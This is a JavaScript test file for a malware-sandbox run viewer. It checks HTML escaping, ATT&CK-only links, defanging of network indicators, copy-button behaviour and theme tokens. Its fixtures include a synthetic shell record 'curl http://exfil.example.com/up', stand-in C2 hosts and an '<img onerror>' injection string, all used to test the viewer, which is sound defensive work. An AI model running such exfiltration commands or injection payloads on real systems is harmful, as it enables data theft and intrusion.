// Tests for the run view renderer: View -> HTML string.
// Run: node --test 'tools/mod-view/test_*.mjs'
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, existsSync } from 'node:fs';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import path from 'node:path';

const here = path.dirname(fileURLToPath(import.meta.url));
const req = createRequire(import.meta.url);
const M = req('./model.js');
req('./render.js');
const data = (n) => readFileSync(path.join(here, n), 'utf8');
const records = data('testdata/sample-run.jsonl').split('\n').filter(Boolean).map((l) => JSON.parse(l));
const V = M.buildView({
  records, marksText: data('testdata/sample-run.marks'), profile: JSON.parse(data('testdata/profile.json')),
  templates: JSON.parse(data('templates.json')),
  meta: { family: 'ExampleFam', familySource: 'MalwareBazaar tag', sha256: 'aa'.repeat(32), device: 'real Android 16 phone' },
  badging: null, staticApk: null,
});
const step = (v) => v.timeline.find((i) => i.kind === 'step');

test('record text is escaped', () => {
  const v = structuredClone(V); step(v).card.title = '<img src=x onerror=1>&';
  const h = M.renderView(v);
  assert.ok(h.includes('&lt;img src=x onerror=1&gt;&amp;') && !h.includes('<img src=x'));
});

test('no interactive control inside another', () => {
  const h = M.renderView(V);
  assert.ok(!/<button[^>]*>(?:(?!<\/button>).)*<(a|button)\b/s.test(h));
  assert.ok(!/<a\b[^>]*>(?:(?!<\/a>).)*<(a|button)\b/s.test(h));
});

test('lab steps render as lab notes, sample steps as cards', () => {
  const h = M.renderView(V);
  assert.match(h, /Lab:<\/b> Granted/);
  assert.equal((h.match(/class="card"/g) || []).length, 4);
});

test('only ATT&CK links leave the page', () => {
  const urls = [...M.renderView(V).matchAll(/href="(https?:[^"]+)"/g)].map((m) => m[1]);
  assert.ok(urls.length > 0 && urls.every((u) => u.startsWith('https://attack.mitre.org/')));
  assert.ok(!/(src|href)="https?:(?!\/\/attack\.mitre\.org)/.test(M.renderView(V)));
});

test('a null step time leaves the slot empty', () => {
  const v = structuredClone(V); step(v).time = null;
  const h = M.renderView(v);
  assert.ok(!h.includes('null') && h.includes('<div class="t"></div>'));
});

test('coverage warning shows above the timeline; absent when null', () => {
  const v = structuredClone(V); v.coverageWarning = 'net <b> was degraded';
  const h = M.renderView(v);
  assert.ok(h.indexOf('class="warn"') > -1 && h.indexOf('class="warn"') < h.indexOf('class="rail"'));
  assert.ok(h.includes('net &lt;b&gt; was degraded'));
  assert.ok(!M.renderView(V).includes('class="warn"'));
});

test('other hosts get their own heading and no copy buttons', () => {
  const v = structuredClone(V); v.otherHosts = ['203.0.113.9:80'];
  const h = M.renderView(v);
  assert.ok(h.includes('<h3 class="other">Other hosts contacted</h3>') && h.includes('<li>203.0.113.9:80</li>'));
  assert.equal((h.match(/class="cp"/g) || []).length, V.iocs.length);
  assert.ok(!M.renderView(V).includes('class="other"'));
});

test('counts in facts are bolded after escaping', () => {
  const v = structuredClone(V); step(v).card.facts = 'a<b> 28 alarms & 12 respawns';
  const h = M.renderView(v);
  assert.ok(h.includes('a&lt;b&gt; <b>28</b> alarms &amp; <b>12</b> respawns'));
});

test('evidence buttons point at hidden panels; glance links hit step ids', () => {
  const h = M.renderView(V);
  for (const m of h.matchAll(/aria-controls="(d\d+)"/g)) assert.ok(h.includes(`id="${m[1]}" hidden`));
  for (const m of h.matchAll(/href="#(e\d+)"/g)) assert.ok(h.includes(`id="${m[1]}"`));
  assert.ok(h.includes('Trace stopped') && h.includes('Limits of this run'));
});

test('a technique id that is not an ATT&CK id gets no link', () => {
  const v = structuredClone(V);
  const c = v.timeline.find((i) => i.kind === 'step' && i.card.techniques.length).card;
  c.techniques = [{ id: 'T1406.002', name: 'Software Packing' }, { id: '../../evil', name: 'X' }, { id: 'T14060', name: 'Y' }];
  const h = M.renderView(v);
  assert.ok(h.includes('href="https://attack.mitre.org/techniques/T1406/002/"'));
  assert.ok(!h.includes('evil/') && !/href="[^"]*T14060/.test(h));
  assert.ok(h.includes('../../evil X') && h.includes('T14060 Y'));
});

const css = readFileSync(path.join(here, 'view.css'), 'utf8');
const phone = [...css.matchAll(/@media\(max-width:900px\)\{((?:[^{}]*\{[^}]*\})*)\}/g)].map((m) => m[1]).join('');

test('below 900 px the page reads: at a glance, timeline, then indicators', () => {
  const order = (sel) => { const m = new RegExp('(^|\\})' + sel.replace('.', '\\.') + '\\{[^}]*order:(-?\\d+)').exec(phone); return m ? +m[2] : 0; };
  assert.match(phone, /\.side\{[^}]*display:contents/);
  assert.ok(order('.glance') < order('.main') && order('.main') < order('.iocs'));
  const h = M.renderView(V);
  assert.ok(h.indexOf('class="main"') < h.indexOf('class="glance"') && h.indexOf('class="glance"') < h.indexOf('class="iocs"'));
});

test('bold counts in a lab note are not lab-coloured, only its lead is', () => {
  assert.ok(css.includes('.labnote>b{') && !/\.labnote b\{/.test(css));
});

// ---- Anubee Desktop theme ----
const LITERAL = {
  dark: { surface: '#0f0e11', panel: '#16151a', 'panel-2': '#1c1a20', bar: '#211f26', border: '#322e38', 'border-soft': '#29262f', text: '#e7e3d9', muted: '#97918a', hover: '#23202a', accent: '#c9a24a', 'accent-bd': '#d8b05a', 'accent-soft': '#c9a24a26', 'accent-fg': '#e0be6a', 'accent-ink': '#17140d', 'warn-bg': '#3a2f12', 'warn-bd': '#5c4a1a', 'warn-fg': '#e8c977', shadow: '0 2px 10px rgba(0,0,0,.35)', 'k-syscall': '#e8845c', 'cat-emulator': '#b888c8', 'cat-hook': '#4fb6a0' },
  light: { surface: '#f5f3ee', panel: '#fbfaf6', 'panel-2': '#f1eee7', bar: '#ede9e0', border: '#dcd6c9', 'border-soft': '#e8e3d8', text: '#201e1b', muted: '#6e675c', hover: '#f6ecea', accent: '#b0812e', 'accent-bd': '#9a6f24', 'accent-soft': '#f2e6cf', 'accent-fg': '#8a6417', 'accent-ink': '#17140d', 'warn-bg': '#fff3cd', 'warn-bd': '#ffe08a', 'warn-fg': '#7a5c00', shadow: '0 1px 4px rgba(0,0,0,.12)', 'k-syscall': '#c25a34', 'cat-emulator': '#8e5aa8', 'cat-hook': '#1e8f7e' },
};
const desktopHtml = path.join(here, '../../../Anubee-Desktop/src/renderer/index.html');
const block = (src, sel) => {
  const i = src.indexOf(sel + ' {') >= 0 ? src.indexOf(sel + ' {') : src.indexOf(sel + '{');
  assert.ok(i >= 0, 'missing block ' + sel);
  const j = src.indexOf('}', i);
  const out = {};
  for (const m of src.slice(i, j).matchAll(/--([\w-]+)\s*:\s*([^;]+);/g)) out[m[1]] = m[2].trim();
  return out;
};
for (const theme of ['dark', 'light']) {
  test(`view.css ${theme} tokens equal Desktop's`, (t) => {
    const mine = block(css, `:root[data-theme=${theme}]`);
    let want = LITERAL[theme];
    if (existsSync(desktopHtml)) {
      const d = block(readFileSync(desktopHtml, 'utf8'), `:root[data-theme="${theme}"]`);
      want = Object.fromEntries(Object.keys(LITERAL[theme]).map((k) => [k, d[k]]));
      assert.deepEqual(want, LITERAL[theme], 'literal table drifted from Desktop');
    } else t.diagnostic('Anubee-Desktop checkout absent; comparing to literal values');
    for (const [k, v] of Object.entries(want)) assert.equal(mine[k], v, `--${k} (${theme})`);
  });
}
test('actor colours resolve to Desktop tokens', () => {
  const root = block(css, ':root');
  assert.equal(root.app, 'var(--k-syscall)');
  assert.equal(root.lab, 'var(--cat-emulator)');
  assert.equal(root.net, 'var(--cat-hook)');
});
test('no dark-only palette is left, no embedded fonts or urls', () => {
  assert.ok(!/@font-face/.test(css) && !/url\(/.test(css));
  assert.ok(css.includes(":root[data-theme=light]") && css.includes(":root[data-theme=dark]"));
  assert.ok(!/light-dark\(/.test(css));
  assert.ok(css.includes("'Inter', system-ui, sans-serif") && css.includes("'JetBrains Mono', ui-monospace, \"SF Mono\", Menlo, monospace"));
  assert.ok(/prefers-color-scheme:\s*light/.test(css));
  assert.ok(!/\.stage\{[^}]*#0e1117/.test(css));
});

test('no actor-coloured fill carries text: glance numbers are classed, not inline-styled', () => {
  const html = M.renderView(V);
  assert.ok(/class="n [al]"/.test(html) && !/class="n[^"]*" style=/.test(html));
});

// ---- final review fixes ----
test('unattributed steps are neutral: their own class, a muted ring and border, a key entry, still in the sample lane', () => {
  const recs = [{ type: 'perm_change', ts_ns: records[0].ts_ns + 5e9, package: 'com.example.sample', category: 'appop', name: 'CAMERA', change: 'granted', old: null, new: 'allow' }];
  const W = M.buildView({ records: recs, marksText: '', profile: { keys: {} }, templates: JSON.parse(data('templates.json')) });
  const h = M.renderView(W);
  assert.match(h, /<div class="ev u" id="e1">/);
  assert.match(h, /class="card"/);                                        // a card in the sample lane, not a lab note
  assert.match(h, /<span class="n u">1<\/span>/);
  assert.ok(!/class="n a"|class="ev a/.test(h));
  assert.match(h, /<span><i style="background:var\(--muted\)"><\/i>Not attributed<\/span><\/div>/);
  assert.match(css, /\.u \.dot,\.n\.u\{border-color:var\(--muted\)\}/);
  assert.match(css, /\.u \.card\{border-left-color:var\(--muted\)\}/);
  assert.ok(!/\.u[^{]*\{[^}]*--app/.test(css));
});

test('a hovered glance row keeps full text contrast', () => {
  assert.match(css, /\.glance a:hover\{[^}]*color:var\(--text\)/);
});

test('facts bold only standalone numbers, never digits inside names', () => {
  const v = structuredClone(V); step(v).card.facts = '0.pobfs · DEX · 1.4 KB · 12 respawns from 48 s · x2 · 3465e6af · a/1/b · 777276-byte';
  const h = M.renderView(v);
  assert.ok(h.includes('0.pobfs · DEX · <b>1.4</b> KB · <b>12</b> respawns from <b>48</b> s · x2 · 3465e6af · a/1/b · <b>777276</b>-byte'), h.match(/class="facts">[^<]*(?:<b>[^<]*<\/b>[^<]*)*/)[0]);
});

test('the end row names its source', () => {
  const v = structuredClone(V); v.timeline[v.timeline.length - 1].text = 'Last record';
  assert.ok(M.renderView(v).includes('<div class="labnote">Last record</div>'));
});

// ---- embedding in a shadow root ----
// A tiny fake DOM: just enough surface for wireView, no dependencies.
function fakeEnv({ panelInShadow = true } = {}) {
  const listeners = {};
  const panel = { hidden: true };
  const ownerDoc = { getElementById: () => null, defaultView: { navigator: {}, getSelection: () => null } };
  const shadow = { ownerDocument: ownerDoc, getElementById: (id) => (panelInShadow && id === 'p1' ? panel : null), getSelection: undefined };
  const mk = (cls, extra) => {
    const attrs = { ...(extra.attrs || {}) };
    const n = {
      textContent: extra.text || '', parentNode: { querySelector: () => null },
      getAttribute: (k) => (k in attrs ? attrs[k] : null), setAttribute: (k, v) => { attrs[k] = v; },
      getRootNode: () => shadow,
      closest: (sel) => (sel === cls || (sel && sel.startsWith('a[') && cls === 'a') ? n : null),
    };
    return n;
  };
  const el = { ownerDocument: ownerDoc, addEventListener: (t, f) => { listeners[t] = f; } };
  const click = (target) => { const ev = { target, defaultPrevented: false, preventDefault() { this.defaultPrevented = true; } }; listeners.click(ev); return ev; };
  return { el, shadow, panel, ownerDoc, mk, click };
}

test('wireView resolves the evidence panel through the button\'s root, so a shadow root works', () => {
  const { el, panel, mk, click } = fakeEnv();
  M.wireView(el);
  const b = mk('.evb', { attrs: { 'aria-expanded': 'false', 'aria-controls': 'p1' } });
  click(b);
  assert.equal(panel.hidden, false); assert.equal(b.getAttribute('aria-expanded'), 'true'); assert.equal(b.textContent, 'Hide evidence');
  click(b);
  assert.equal(panel.hidden, true); assert.equal(b.getAttribute('aria-expanded'), 'false'); assert.equal(b.textContent, 'Evidence');
});

test('wireView with a copy hook calls it with the data-copy value and shows Copied', async () => {
  const { el, mk, click } = fakeEnv();
  const got = [];
  M.wireView(el, { copy: (t) => { got.push(t); return Promise.resolve(); } });
  const c = mk('.cp', { attrs: { 'data-copy': '203.0.113.7' }, text: 'Copy' });
  click(c);
  await new Promise((r) => setImmediate(r));
  assert.deepEqual(got, ['203.0.113.7']); assert.equal(c.textContent, 'Copied');
});

test('a rejecting copy hook falls back to Select and copy', async () => {
  const { el, mk, click } = fakeEnv();
  M.wireView(el, { copy: () => Promise.reject(new Error('no')) });
  const c = mk('.cp', { attrs: { 'data-copy': 'x' }, text: 'Copy' });
  click(c);
  await new Promise((r) => setImmediate(r));
  assert.equal(c.textContent, 'Select and copy');
});

test('a throwing copy hook also falls back', () => {
  const { el, mk, click } = fakeEnv();
  M.wireView(el, { copy: () => { throw new Error('sync'); } });
  const c = mk('.cp', { attrs: { 'data-copy': 'x' }, text: 'Copy' });
  click(c);
  assert.equal(c.textContent, 'Select and copy');
});

test('openLink takes ATT&CK links and stops the default navigation', () => {
  const { el, mk, click } = fakeEnv();
  const opened = [];
  M.wireView(el, { openLink: (u) => opened.push(u) });
  const a = mk('a', { attrs: { href: 'https://attack.mitre.org/techniques/T1417/' } });
  const ev = click(a);
  assert.deepEqual(opened, ['https://attack.mitre.org/techniques/T1417/']); assert.equal(ev.defaultPrevented, true);
});

test('without opts a link click is left alone', () => {
  const { el, mk, click } = fakeEnv();
  M.wireView(el);
  const ev = click(mk('a', { attrs: { href: 'https://attack.mitre.org/techniques/T1417/' } }));
  assert.equal(ev.defaultPrevented, false);
});

test('view.css :host carries only alias tokens as var() and non-colour body rules, never colours or theme selection', () => {
  const hostRules = [...css.matchAll(/(^|\})\s*([^{}@]*:host[^{}]*)\{([^}]*)\}/g)];
  assert.ok(hostRules.length > 0, 'a :host rule exists');
  for (const m of hostRules) {
    assert.ok(!/data-theme|prefers-color-scheme/.test(m[2]), m[2]);
    assert.ok(!/#[0-9a-f]{3,8}\b|rgba?\(|hsla?\(/i.test(m[3]), m[3]);
  }
  const hostBody = hostRules.map((m) => m[3]).join(';');
  const rootBlock = css.match(/^:root\{([^}]*)\}/m)[1];
  const aliases = [...rootBlock.matchAll(/(--[\w-]+):(var\([^)]*\))/g)];
  assert.ok(aliases.length >= 3);
  for (const [, k, v] of aliases) assert.ok(hostBody.includes(`${k}:${v}`), `${k} on :host`);
  const bodyDecl = css.match(/^body\{([^}]*)\}/m)[1];
  assert.ok(hostBody.includes(bodyDecl), 'the body rule is mirrored on :host');
  assert.ok(/^:root:not\(\[data-theme\]\),:root\[data-theme=dark\]\{color-scheme:dark;--surface:#0f0e11/m.test(css), ':root blocks unchanged');
});

// ---- defanged network values ----
const netRun = () => {
  const mk = (sec, host) => ({ type: 'net', pid: 1, ts_ns: 1e9 + sec * 1e9, event: 'open', proto: 'tcp', dest: host, host, host_source: 'http' });
  const recs = [...[1, 10, 20, 30].map((s) => mk(s, 'c2.example.net:8443')), mk(40, '198.51.100.7:80'),
    { type: 'net', pid: 1, ts_ns: 1.5e9, event: 'dns', proto: null, dest: null, host: 'lookup.example.org', host_source: 'netd' },
    { type: 'execve', pid: 1, ts_ns: 45e9, filename: '/system/bin/sh', argv: ['sh', '-c', 'curl http://exfil.example.com/up'] }];
  return M.buildView({ records: recs, marksText: '', profile: { keys: {} }, templates: JSON.parse(data('templates.json')), pkg: 'com.example.sample' });
};

test('the raw form of a network value appears only in a Copy raw button', () => {
  const h = M.renderView(netRun());
  const rawAttrs = h.match(/data-copy="[^"]*"[^>]*>Copy raw</g) || [];
  assert.equal(rawAttrs.length, 2);                                  // the C2 and the looked-up domain
  const rest = h.replace(/<button[^>]*class="cp raw"[^>]*>Copy raw<\/button>/g, '');
  for (const raw of ['c2.example.net', '198.51.100.7', 'lookup.example.org', 'exfil.example.com']) {
    assert.ok(!rest.includes(raw), raw + ' leaked');
    if (raw !== 'exfil.example.com' && raw !== '198.51.100.7') assert.ok(h.includes('data-copy="' + raw), raw + ' not copyable raw');
  }
  assert.ok(h.includes('data-copy="c2.example[.]net:8443">Copy</button>'));
  assert.ok(h.includes('com.example.sample') && h.includes('href="https://attack.mitre.org/techniques/'));
  assert.equal((M.renderView(V).match(/Copy raw/g) || []).length, 1);   // the fixture's C2 only
});

test('Copy raw copies the raw value through the same hook and goes back to its own label', async () => {
  const { el, mk, click } = fakeEnv();
  const got = [];
  M.wireView(el, { copy: (t) => { got.push(t); return Promise.resolve(); } });
  const c = mk('.cp', { attrs: { 'data-copy': '203.0.113.7', class: 'cp raw' }, text: 'Copy raw' });
  click(c);
  await new Promise((r) => setImmediate(r));
  assert.deepEqual(got, ['203.0.113.7']); assert.equal(c.textContent, 'Copied');
  await new Promise((r) => setTimeout(r, 1700));
  assert.equal(c.textContent, 'Copy raw');
});

test('the Select and copy fallback of Copy raw exposes the raw value, then restores the shown one', async () => {
  const { el, ownerDoc, shadow, mk, click } = fakeEnv();
  const dd = { textContent: '203.0.113[.]7' };
  const picked = [];
  ownerDoc.createRange = () => ({ selectNodeContents: (n) => picked.push(n.textContent) });
  shadow.getSelection = () => ({ removeAllRanges() {}, addRange() {} });
  M.wireView(el, { copy: () => Promise.reject(new Error('no')) });
  const c = mk('.cp', { attrs: { 'data-copy': '203.0.113.7', class: 'cp raw' }, text: 'Copy raw' });
  c.parentNode = { querySelector: () => dd };
  click(c);
  await new Promise((r) => setImmediate(r));
  assert.deepEqual(picked, ['203.0.113.7']); assert.equal(c.textContent, 'Select and copy');
  await new Promise((r) => setTimeout(r, 1700));
  assert.equal(dd.textContent, '203.0.113[.]7'); assert.equal(c.textContent, 'Copy raw');
  // the plain Copy fallback still selects the shown value
  const c2 = mk('.cp', { attrs: { 'data-copy': '203.0.113[.]7', class: 'cp' }, text: 'Copy' });
  c2.parentNode = { querySelector: () => dd };
  click(c2);
  await new Promise((r) => setImmediate(r));
  assert.deepEqual(picked, ['203.0.113.7', '203.0.113[.]7']);
});

for (const mode of ['rejecting', 'resolving']) {
  test(`a second click inside the restore window never sticks a label or the raw value (${mode} copy)`, async () => {
    const { el, ownerDoc, shadow, mk, click } = fakeEnv();
    const dd = { textContent: '203.0.113[.]7' };
    ownerDoc.createRange = () => ({ selectNodeContents() {} });
    shadow.getSelection = () => ({ removeAllRanges() {}, addRange() {} });
    M.wireView(el, { copy: () => (mode === 'rejecting' ? Promise.reject(new Error('no')) : Promise.resolve()) });
    const raw = mk('.cp', { attrs: { 'data-copy': '203.0.113.7', class: 'cp raw' }, text: 'Copy raw' });
    const plain = mk('.cp', { attrs: { 'data-copy': '203.0.113[.]7', class: 'cp' }, text: 'Copy' });
    raw.parentNode = plain.parentNode = { querySelector: () => dd };
    for (const b of [raw, plain]) { click(b); await new Promise((r) => setImmediate(r)); click(b); await new Promise((r) => setImmediate(r)); }
    await new Promise((r) => setTimeout(r, 1800));
    assert.equal(raw.textContent, 'Copy raw'); assert.equal(plain.textContent, 'Copy');
    assert.equal(dd.textContent, '203.0.113[.]7');
  });
}
